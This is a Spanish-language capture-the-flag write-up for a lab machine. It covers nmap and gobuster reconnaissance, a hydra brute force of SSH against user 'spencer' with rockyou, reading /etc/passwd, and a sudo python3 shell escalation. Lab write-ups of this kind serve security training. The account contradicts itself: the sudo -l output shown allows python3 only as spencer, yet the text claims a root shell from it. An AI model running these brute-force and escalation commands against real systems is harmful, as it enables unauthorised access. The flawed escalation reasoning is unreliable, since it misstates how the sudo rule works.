# 🕵️ Writeup – Máquina *Pequeñas Mentirosas*

## 🔎 Reconocimiento
Se comenzó con un escaneo completo de puertos y versiones usando **nmap**:

```bash
nmap -sS -sV -sc -p- -n 172.17.0.2
```

El resultado mostró dos servicios principales:
- **22/tcp → OpenSSH 9.2p1**
- **80/tcp → Apache 2.4.62**

![nmap](7.png)

Esto indicó que los vectores de entrada serían SSH o la web.

---

## 🌐 Enumeración Web
Al abrir el navegador en `http://172.17.0.2/` apareció únicamente un mensaje:

> **“Pista: Encuentra la clave para A en los archivos.”**

![web pista](image9.png)

Con **gobuster** se enumeraron directorios y archivos:

```bash
gobuster dir -u http://172.17.0.2 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -x php,html,txt
```

Resultados:
- `/index.html`
- `/server-status` (403)

![gobuster](image6.png)

No había mucho más, así que se pasó a probar fuerza bruta en SSH.

---

## 🔑 Ataque de fuerza bruta a SSH
Con **hydra** contra el usuario `spencer`:

```bash
hydra -l spencer -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2 -f -t 4
```

Credenciales encontradas:
- **Usuario:** `spencer`
- **Password:** `password1`

![hydra spencer](image1.png)

---

## 🖥️ Acceso inicial
Con esas credenciales se accedió por SSH:

```bash
ssh spencer@172.17.0.2
```

![ssh spencer](11.png)

---

## 👤 Enumeración interna
Se listaron los usuarios del sistema:

```bash
cat /etc/passwd
```

![passwd](image5.png)

Usuario interesante identificado: **`a`**.

---

## 📌 Sudo y permisos
Al revisar permisos de `spencer` con `sudo -l`:

```bash
sudo -l
```

Salida:

```
(spencer) NOPASSWD: /usr/bin/python3
```

![sudo -l](10.png)

---

## 🚀 Escalada de privilegios
Con esa información:

```bash
sudo python3 -c 'import os; os.system("/bin/sh")'
whoami
```

Resultado:

```
root
```

![root](image8.png)

---

## 🎯 Conclusión
La intrusión se resolvió en varias fases:

1. Reconocimiento con Nmap → servicios SSH y HTTP.  
2. Enumeración web → pista hacia usuario `A`.  
3. Fuerza bruta con Hydra → credenciales de `spencer`.  
4. Acceso SSH como `spencer`.  
5. Enumeración de usuarios y privilegios.  
6. Escalada directa a root usando **sudo + python3**.  

El vector final fue un error de configuración en `sudo` que permitió a `spencer` ejecutar Python como root sin contraseña.
